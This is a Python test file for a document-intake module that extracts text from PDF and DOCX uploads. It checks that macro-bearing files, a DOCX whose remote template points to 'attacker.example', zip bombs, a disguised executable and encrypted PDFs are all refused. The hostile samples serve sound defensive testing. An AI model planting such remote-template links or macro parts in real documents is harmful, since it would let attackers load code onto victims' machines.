import io
import zipfile

import docx
import pytest
from pypdf import PdfReader, PdfWriter
from reportlab.pdfgen import canvas

from kb.file_intake import MAX_UNZIPPED, IntakeRefused, extract


def _pdf(pages: list[str]) -> bytes:
    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    for text in pages:
        if text:
            c.drawString(72, 720, text)
        c.showPage()
    c.save()
    return buf.getvalue()


def _docx(paragraphs: list[tuple[str, str | None]]) -> bytes:
    d = docx.Document()
    for text, style in paragraphs:
        d.add_heading(text, level=1) if style == "h1" else d.add_paragraph(text)
    buf = io.BytesIO()
    d.save(buf)
    return buf.getvalue()


def _rezip(data: bytes, extra: dict[str, bytes]) -> bytes:
    src, out = zipfile.ZipFile(io.BytesIO(data)), io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for item in src.infolist():
            z.writestr(item, extra.pop(item.filename, src.read(item.filename)))
        for name, payload in extra.items():
            z.writestr(name, payload)
    return out.getvalue()


def test_pdf_text_is_kept_per_page():
    f = extract("plan.pdf", _pdf(["Bonus is 1200 INR", "Peak hours are 8 to 11"]))
    assert f.kind == "pdf" and [p.number for p in f.pages] == [1, 2] and "1200" in f.pages[0].text


def test_type_is_decided_by_content_not_name():
    assert extract("looks-like.pdf", b"plain text after all").kind == "txt"
    with pytest.raises(IntakeRefused, match="only PDF, DOCX"):
        extract("notes.txt", b"MZ\x90\x00\x03 windows executable")


def test_docx_headings_become_markdown_sections():
    f = extract("sla.docx", _docx([("Refund SLA", "h1"), ("Refunds settle within 72 hours.", None)]))
    assert f.kind == "docx" and f.text.startswith("# Refund SLA") and "72 hours" in f.text


def test_macro_and_remote_template_word_files_are_refused():
    base = _docx([("hello", None)])
    with pytest.raises(IntakeRefused, match="macro"):
        extract("evil.docm", _rezip(base, {"word/vbaProject.bin": b"\x00" * 64}))
    rels = (b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            b'<Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
            b'Target="https://attacker.example/t.dotm" TargetMode="External"/></Relationships>')
    with pytest.raises(IntakeRefused, match="remote templates"):
        extract("evil.docx", _rezip(base, {"word/_rels/settings.xml.rels": rels}))


def test_zip_bomb_is_refused_before_parsing():
    bomb = _rezip(_docx([("x", None)]), {"word/media/pad.bin": b"\x00" * (MAX_UNZIPPED + 1)})
    with pytest.raises(IntakeRefused, match="expands"):
        extract("bomb.docx", bomb)


def test_encrypted_and_textless_pdfs_are_refused():
    writer = PdfWriter(clone_from=PdfReader(io.BytesIO(_pdf(["secret"]))))
    writer.encrypt("pw")
    buf = io.BytesIO()
    writer.write(buf)
    with pytest.raises(IntakeRefused, match="encrypted"):
        extract("locked.pdf", buf.getvalue())
    with pytest.raises(IntakeRefused, match="OCR"):
        extract("scan.pdf", _pdf([""]))  # no text layer, like a scanned page


def test_scanned_pdf_page_is_read_through_ocr():
    from PIL import Image
    from reportlab.lib.utils import ImageReader

    png = io.BytesIO()
    Image.new("RGB", (40, 20), "white").save(png, "PNG")
    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    c.drawImage(ImageReader(io.BytesIO(png.getvalue())), 72, 600, 200, 100)  # a page that is only a picture
    c.showPage()
    c.save()
    seen = []
    got = extract("scan.pdf", buf.getvalue(), ocr=lambda image: seen.append(image) or "Payment is due within 30 days.")
    assert seen and got.pages[0].text == "Payment is due within 30 days." and got.pages[0].number == 1
    assert extract("text.pdf", _pdf(["typed text"]), ocr=lambda image: "never used").pages[0].text == "typed text"
